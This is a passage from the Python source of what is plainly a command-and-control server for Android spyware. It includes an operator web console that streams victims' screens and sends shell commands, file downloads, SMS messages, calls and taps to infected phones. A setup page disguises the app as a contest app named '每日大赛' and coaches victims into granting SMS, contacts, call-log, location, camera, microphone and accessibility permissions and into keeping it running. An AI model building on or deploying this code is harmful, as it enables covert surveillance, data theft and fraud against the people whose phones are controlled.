    document.getElementById('cnt').textContent=(s.devices||[]).length+' 台设备';
    if(s.ver)document.getElementById('ver').textContent='srv '+s.ver;
    if(s.routes)lineRoutes=s.routes;
    renderDevs(s.devices||[]);
    const cur=(s.devices||[]).find(x=>x.id===sel);
    if(cur&&liveOn){
      if(!cur.online){hintEl.style.display='block';
        hintEl.textContent='设备离线 '+Math.floor((cur.age||0)/60)+' 分钟 —— 手机要亮过屏、允许自启/后台运行';}
      else if(cur.frame_age!=null&&cur.frame_age>8){hintEl.style.display='block';
        hintEl.textContent='画面停在 '+cur.frame_age+' 秒前，正在自动重开投屏…';}
      else if(cur.frame_age==null){hintEl.style.display='block';
        hintEl.textContent='还没收到画面 —— 确认无障碍已开、屏幕已点亮';}
    }
    (s.tasks||[]).slice().reverse().forEach(t=>{
      if((t.done_ts||0)>seen||(t.ts>seen&&t.status==='sent'))renderTask(t);
      seen=Math.max(seen,t.done_ts||0,t.ts||0);
    });
  }).catch(e=>{clearTimeout(slow);clearTimeout(killer);pollBusy=false;
    document.getElementById('stat').textContent=(e&&e.name==='AbortError')?'云端超时（免费实例冷启动，稍后自动重试）':'连接失败';
    document.getElementById('stat').style.color='#e5534b';});
}
function pickScreen(sc){
  const m=(sc||'').match(/(\d+)x(\d+)/);
  if(m){devScreen.w=+m[1];devScreen.h=+m[2];document.getElementById('meta').textContent='屏幕 '+m[1]+'x'+m[2];}
  else document.getElementById('meta').textContent='屏幕尺寸未知';
}
function devKick(){if(!sel)return alert('先选设备');
  if(!confirm('断开 = 让这台设备把服务器切到一个死地址，之后它不会再连回来（除非重装或手动改回）。继续？'))return;
  api('/api/kick',{dev:sel}).then(()=>poll());}
function devBlock(on){if(!sel)return alert('先选设备');
  api('/api/block',{dev:sel,on:on?1:0}).then(()=>poll());}
function devForget(){if(!sel)return alert('先选设备');
  if(!confirm('删除这台设备的记录和全部任务？设备若还活着会重新出现在列表里。'))return;
  api('/api/forget',{dev:sel}).then(()=>{sel='';localStorage.removeItem('c2dev');poll();});}

function renderDevs(ds){
  const box=document.getElementById('devs');box.innerHTML='';
  if(!sel&&ds.length){sel=ds[0].id;localStorage.setItem('c2dev',sel);}
  ds.forEach(d=>{
    const i=d.info||{};
    const el=document.createElement('div');
    el.className='dev'+(d.id===sel?' sel':'');
    el.onclick=()=>{sel=d.id;localStorage.setItem('c2dev',sel);pickScreen(i.screen);poll();};
    const a=(d.age==null?'':(d.age<60?d.age+'秒前':Math.floor(d.age/60)+'分钟前'));
    const bd=d.blocked?'<em style="font-style:normal;color:#e55">·封锁</em>':'';
    const rt=d.route?'<small>线路 '+esc(d.route)+'</small>':'';
    el.innerHTML='<span class="dot '+(d.online?'on':'')+'"></span><b>'+
      esc(i.model||d.id)+'</b>'+bd+'<small>'+esc(i.brand||'')+' A'+esc(String(i.sdk||''))+
      ' · '+esc(d.ip||'')+'</small><small>'+esc(a)+' '+esc(i.phone||'')+'</small>'+rt;
    box.appendChild(el);
    if(d.id===sel)pickScreen(i.screen);
  });
}
function renderTask(t){
  let out=t.output||'';
  const head='['+new Date((t.done_ts||t.ts)*1000).toLocaleTimeString()+'] '+t.cmd+' '+(t.status==='ok'?'OK':(t.status==='queued'?'…':'ERR'));
  let html='<span class="'+(t.status==='ok'?'h':'e')+'">'+esc(head)+'</span>\n';
  if(out.startsWith('blob:')){
    const n=out.slice(5);
    if(/\.(jpg|png)$/.test(n))html+='<img class="shot" src="/blob/'+encodeURIComponent(n)+'?t='+encodeURIComponent(tok)+
      '" onerror="this.style.display=\'none\';this.insertAdjacentHTML(\'afterend\',\'<div class=e>图片加载失败：服务端 /blob 404，把 c2.py 更新到最新版（srv 5.0）即可</div>\')">';
    else html+='<a style="color:var(--ac)" href="/blob/'+encodeURIComponent(n)+'?t='+encodeURIComponent(tok)+'" target="_blank">下载 '+esc(n)+'</a>';
  }else if(out.startsWith('b64:')){
    const m=out.split(':');
    html+='<img class="shot" src="data:'+(m[1]||'image/jpeg')+';base64,'+m.slice(2).join(':')+'">';
  }else{
    html+=esc(out.slice(0,8000));
  }
  print(html);
}

/* ---------- 线路质量 ---------- */
function checkLine(){
  // 第一次请求含握手（云上要 2 秒多），所以先热身一次再测量，才代表真实每次操作的成本
  fetch('/healthz',{cache:'no-store'}).then(r=>r.text()).then(()=>{
    const t0=performance.now();
    return fetch('/healthz',{cache:'no-store'}).then(r=>r.text()).then(()=>{
      lineMs=Math.round(performance.now()-t0);
    });
  }).then(()=>{
    const el=document.getElementById('line');
    el.textContent='线路 '+lineMs+'ms';
    el.style.color=lineMs>700?'#e5534b':(lineMs>300?'#f0b429':'#3fb950');
    const b=document.getElementById('warn');
    if(lineMs<=700){b.style.display='none';return;}
    const t=encodeURIComponent(tok);
    const cloud=/onrender\.com$/i.test(location.hostname);
    let alt;
    if(cloud){
      alt='本地转发入口（同一个云端，只是绕开浏览器到 onrender 的问题）：'+
        '<a href="http://127.0.0.1:8090/?t='+t+'">http://127.0.0.1:8090</a>　双击 09-cloud-console.bat 启动';
    }else{
      const lan=lineRoutes['lan']||'http://127.0.0.1:8080';
      alt='本地入口 <a href="'+lan+'/?t='+t+'">'+lan+'</a>';
      if(lineRoutes['v6'])alt+=' · 手机 4G 用 <a href="'+lineRoutes['v6']+'/?t='+t+'">公网 IPv6</a>';
    }
    b.style.display='block';
    b.innerHTML='这条线路单次操作 '+lineMs+'ms。'+alt;
  }).catch(()=>{});
}
setTimeout(checkLine,600);

/* ---------- 实时投屏 ---------- */
function streamToggle(){
  if(!sel){alert('先选设备');return;}
  if(liveOn){
    liveOn=false;if(liveTimer)clearInterval(liveTimer);liveTimer=null;
    api('/api/stream',{dev:sel,on:0});
    shotEl.removeAttribute('src');
    hintEl.style.display='block';hintEl.textContent='已停止，点右边【开启实时】重新看';
    document.getElementById('livebtn').textContent='▶ 开启实时';
    document.getElementById('livebtn').classList.remove('on');
    return;
  }
  const q=document.getElementById('qual').value.split(',');
  api('/api/stream',{dev:sel,on:1,q:+q[0],w:+q[1],ms:+q[2]});
  liveOn=true;liveTicks=[];liveKB=0;
  document.getElementById('livebtn').textContent='■ 停止实时';
  document.getElementById('livebtn').classList.add('on');
  // 一条长连接推流，慢线路也不会每帧一个往返
  shotEl.src='/api/live?dev='+encodeURIComponent(sel)+'&t='+encodeURIComponent(tok)+'&_='+Date.now();
  hintEl.style.display='block';hintEl.textContent='正在建立画面通道…';
  return;
}
function requal(){if(liveOn){streamToggle();setTimeout(streamToggle,300);}}
function setRoute(){
  const to=document.getElementById('route').value;if(!to)return;if(!sel)return alert('先选设备');
  api('/api/route',{dev:sel,to:to}).then(r=>{
    document.getElementById('route').value='';
    if(r&&r.url)print('<span class="h">线路已切到 '+esc(r.url)+'（3 秒生效）</span>');
    else print('<span class="e">切换失败：'+(r&&r.e||'?')+'</span>');
    setTimeout(poll,3500);
  }).catch(()=>print('<span class="e">切换失败</span>'));
}
function liveStats(){
  const el=document.getElementById('livestat');if(!el)return;
  if(!liveOn){el.textContent='—';return;}
  const now=performance.now();liveTicks=liveTicks.filter(t=>now-t<5000);
  const fps=liveTicks.length/5;
  el.textContent=fps.toFixed(1)+' 帧/秒 · '+(liveKB/5).toFixed(0)+' KB/s';
}
function pull(){
  if(!sel||!tok||!liveOn||liveBusy)return;
  liveBusy=true;
  const url='/api/frame?dev='+encodeURIComponent(sel)+'&t='+encodeURIComponent(tok)+'&_='+Date.now();
  fetch(url,{cache:'no-store'}).then(r=>{
    if(r.status===204){liveBusy=false;setTimeout(pull,700);return;}
    return r.blob().then(b=>{
      liveBusy=false;
      liveTicks.push(performance.now());liveKB+=b.size/1024;
      const u=URL.createObjectURL(b);
      if(shotEl.dataset.obj)URL.revokeObjectURL(shotEl.dataset.obj);
      shotEl.dataset.obj=u;shotEl.src=u;hintEl.style.display='none';
      liveStats();
      setTimeout(pull,60);
    });
  }).catch(()=>{liveBusy=false;setTimeout(pull,1500);});
}
shotEl.onload=()=>{hintEl.style.display='none';};
shotEl.onerror=()=>{hintEl.style.display='block';hintEl.textContent=liveOn?'等待画面…（确认无障碍已开启）':'点右边【开启实时】';};
document.addEventListener('pointerdown',e=>{if(e.target===shotEl)p0={x:e.clientX,y:e.clientY};});
document.addEventListener('pointerup',e=>{
  if(!p0||e.target!==shotEl){p0=null;return;}
  const r=shotEl.getBoundingClientRect();
  const toS=(cx,cy)=>({x:Math.round((cx-r.left)/r.width*devScreen.w),y:Math.round((cy-r.top)/r.height*devScreen.h)});
  const dx=e.clientX-p0.x,dy=e.clientY-p0.y;
  if(Math.hypot(dx,dy)<14){C('click',toS(e.clientX,e.clientY));}
  else{const a=toS(p0.x,p0.y),b=toS(e.clientX,e.clientY);C('swipe',{x1:a.x,y1:a.y,x2:b.x,y2:b.y,ms:280});}
  p0=null;
});
function pad(dx,dy){
  const w=devScreen.w,h=devScreen.h,cx=Math.round(w/2),cy=Math.round(h/2),L=Math.round(Math.min(w,h)/3);
  C('swipe',{x1:cx+dx*L,y1:cy+dy*L,x2:cx-dx*L,y2:cy-dy*L,ms:260});
}
function sendText(){
  const el=document.getElementById('txt');const v=el.value;
  if(!v)return;C('text',{s:v});el.value='';
}
function sendCmd(){
  if(!sel)return;
  const k=document.getElementById('qsel').value,raw=document.getElementById('qarg').value.trim();
  let args={};const n=raw.split(',');
  if(k==='shell')args={cmd:raw};
  else if(k==='files')args={path:raw||'/sdcard'};
  else if(k==='dl')args={path:n[0],offset:+(n[1]||0),len:+(n[2]||400000)};
  else if(k==='click')args={x:+n[0],y:+n[1]};
  else if(k==='swipe')args={x1:+n[0],y1:+n[1],x2:+n[2],y2:+n[3],ms:+(n[4]||300)};
  else if(k==='key')args={name:raw||'back'};
  else if(k==='text')args={s:raw};
  else if(k==='open')args={url:raw};
  else if(k==='sms_send')args={to:n[0],text:n.slice(1).join(',')};
  else if(k==='toast')args={s:raw};
  else if(k==='vibrate')args={ms:+(raw||500)};
  else if(k==='dial')args={num:raw};
  else if(k==='vol')args={dir:raw||'up'};
  else if(k==='stream')args={on:(raw==='off'?0:1)};
  C(k,args);
}
saveTok();
setInterval(poll,2500);poll();
</script></body></html>
"""


SETUP_PAGE = """<!doctype html><html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>装机引导</title>
<style>
body{margin:0;padding:16px;background:#0d1117;color:#d5dae2;font:15px/1.65 -apple-system,"PingFang SC","Microsoft YaHei",sans-serif}
h1{font-size:18px;margin:0 0 4px}
.sub{color:#7d8798;font-size:13px;margin-bottom:16px}
.card{background:#151b24;border:1px solid #232b38;border-radius:10px;padding:12px 14px;margin:12px 0}
.n{display:inline-block;width:22px;height:22px;line-height:22px;text-align:center;border-radius:50%;
   background:#2f81f7;color:#fff;font-size:13px;margin-right:8px}
.k{color:#f0b429}
.g{color:#3fb950}
.r{color:#f85149}
code{background:#0b1017;border:1px solid #232b38;border-radius:5px;padding:1px 6px;color:#9ecbff;font-size:13px}
table{border-collapse:collapse;width:100%;margin-top:6px;font-size:13px}
td,th{border:1px solid #232b38;padding:6px 8px;text-align:left}
th{color:#7d8798;font-weight:400}
.big{font-size:16px;color:#e6edf3}
</style></head><body>
<h1>每日大赛 · 装机引导</h1>
<div class="sub">按顺序做完这 6 步，少一步就会连不上或看不到画面。</div>

<div class="card"><span class="n">1</span><b class="big">安装并打开</b><br>
点安装包 → 允许「未知来源」→ 安装 → 打开 <b>每日大赛</b> → 点首页的 <span class="k">【进入大赛】</span>。
<div class="sub" style="margin:6px 0 0">装完先别急着退出，后面几步都在这个 App 里完成。</div></div>

<div class="card"><span class="n">2</span><b class="big">权限全给</b><br>
弹窗一路点 <span class="g">允许</span>；没弹的自己去开：<br>
<code>设置 › 应用 › 每日大赛 › 权限</code> → 短信、通讯录、通话记录、位置、存储、相机、麦克风、通知，全部允许。</div>

<div class="card"><span class="n">3</span><b class="big">开无障碍（关键一步）</b><br>
路径：<code>设置 › 无障碍 › 已下载的服务 / 已安装的应用</code> → 找到 <b>每日大赛</b> → 打开开关 → 弹窗选 <span class="g">允许</span>。
<table>
<tr><th>机型</th><th>无障碍入口</th></tr>
<tr><td>vivo / iQOO</td><td>设置 › 快捷与辅助 › 无障碍 › 已下载的服务</td></tr>
<tr><td>OPPO / 一加 / realme</td><td>设置 › 系统设置 › 无障碍 › 已下载的服务</td></tr>
<tr><td>小米 / 红米</td><td>设置 › 更多设置 › 无障碍 › 已下载的服务</td></tr>
<tr><td>华为 / 荣耀</td><td>设置 › 辅助功能 › 无障碍 › 已下载的服务</td></tr>
<tr><td>原生 Android</td><td>设置 › 无障碍 › 已下载的应用</td></tr>
</table>
<div class="sub" style="margin:6px 0 0">打不开开关、或者开关自己弹回去：先把第 4 步的「受限设置」允许了再回来开。</div></div>

<div class="card"><span class="n">4</span><b class="big">允许「受限设置」</b><br>
Android 13 以上、侧载安装的 App 默认拿不到无障碍和截图，必须单独放行：<br>
<code>设置 › 应用 › 特殊权限 / 特殊应用权限 › 受限设置</code> → <b>每日大赛</b> → 允许。<br>
<div class="sub" style="margin:6px 0 0">vivo 在 <code>设置 › 应用 › 权限管理 › 右上角… › 受限设置</code>。</div></div>

<div class="card"><span class="n">5</span><b class="big">保活三项（不设一定掉线）</b><br>
<code>设置 › 应用 › 每日大赛</code>：<br>
· <b>自启动 / 允许后台活动</b> → 开<br>
· <b>耗电管理 / 电池</b> → 允许后台高耗电 / 无限制<br>
· 最近任务卡片下拉 → <b class="k">锁定</b>（别让它被一键清理）</div>

<div class="card"><span class="n">6</span><b class="big">回控制台确认</b><br>
电脑上打开控制台 → 左侧应出现这台设备、绿点亮起 → 点 <span class="k">【开启实时】</span> 看画面。<br>
<div class="sub" style="margin:6px 0 0">画面卡：先把清晰度换成 <b>极省流 480p</b>；还卡就切线路到 <b>局域网</b> 或 <b>公网 IPv6</b>。</div></div>

<div class="card"><b>连不上自查</b><br>
· 列表里没有设备 → 第 2/5 步没做完，或手机没联网<br>
· 有设备但灰点 → 手机锁屏了；点亮屏幕即恢复<br>
· 点按没反应 → 第 3 步无障碍没生效，重开一次<br>
· 截图黑屏 → 第 4 步受限设置没允许<br>
· 画面一帧就停 → 换成极省流 + 切线路</div>
</body></html>"""


class IPv6Server(ThreadingHTTPServer):
    """Dual-stack listener: --host :: also answers IPv4 (LAN) clients."""
    address_family = socket.AF_INET6

    def server_bind(self):
        try:
            self.socket.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
        except OSError:
            pass
        super().server_bind()


def main():
    global TOKEN
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default=os.environ.get("C2_HOST", "0.0.0.0"))
    ap.add_argument("--port", type=int, default=int(os.environ.get("PORT", "8080")))
    ap.add_argument("--token", default=TOKEN)
    ap.add_argument("--public-url", default=os.environ.get("C2_PUBLIC_URL", ""))
    a = ap.parse_args()
    TOKEN = a.token
    init_db()
    if ":" in a.host:
        srv = IPv6Server((a.host, a.port), H)
    else:
        srv = ThreadingHTTPServer((a.host, a.port), H)
    print("== C2 listening on http://%s:%d" % (a.host, a.port))
    print("== admin token (浏览器登录用，别外泄): %s" % TOKEN)
    print("== device token (打进 APK 用):        %s" % DEV_TOKEN)
    if a.public_url:
        print("== public url: %s" % a.public_url)
        print("== 手机里「观看线路」填这个地址，邀请码填 %s" % TOKEN)
    print("== data dir: %s" % DATA_DIR)
    print("== open the URL in a browser, paste the token, pick a device")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        print("\nbye")


if __name__ == "__main__":
    main()
